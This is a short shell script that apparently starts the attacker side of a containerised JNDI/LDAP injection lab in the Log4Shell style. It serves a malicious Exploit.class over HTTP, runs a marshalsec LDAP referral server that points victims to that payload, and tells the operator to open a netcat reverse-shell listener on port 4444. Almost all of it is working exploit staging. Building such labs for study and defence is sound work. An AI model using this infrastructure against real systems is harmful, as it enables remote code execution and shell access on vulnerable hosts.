#!/bin/sh
# Starts the two attacker services and keeps the container alive.
# The reverse-shell listener (nc) is started on demand from the runbook so the
# operator can interact with it in their own terminal.
set -e

echo "[attacker] serving payload (Exploit.class) over HTTP on :8888"
cd /payload && python3 -m http.server 8888 >/var/log/http.log 2>&1 &

echo "[attacker] starting marshalsec LDAP referral server on :1389"
java -cp /opt/marshalsec.jar marshalsec.jndi.LDAPRefServer \
    "http://attacker:8888/#Exploit" 1389 >/var/log/ldap.log 2>&1 &

echo "[attacker] ready."
echo "[attacker]   LDAP referral : ldap://attacker:1389/Exploit"
echo "[attacker]   HTTP payload  : http://attacker:8888/Exploit.class"
echo "[attacker]"
echo "[attacker] To catch an interactive shell, run this in another terminal:"
echo "[attacker]   docker compose exec attacker nc -lvnp 4444"
echo "[attacker]"

# Keep the container running and surface the service logs.
tail -f /var/log/ldap.log /var/log/http.log
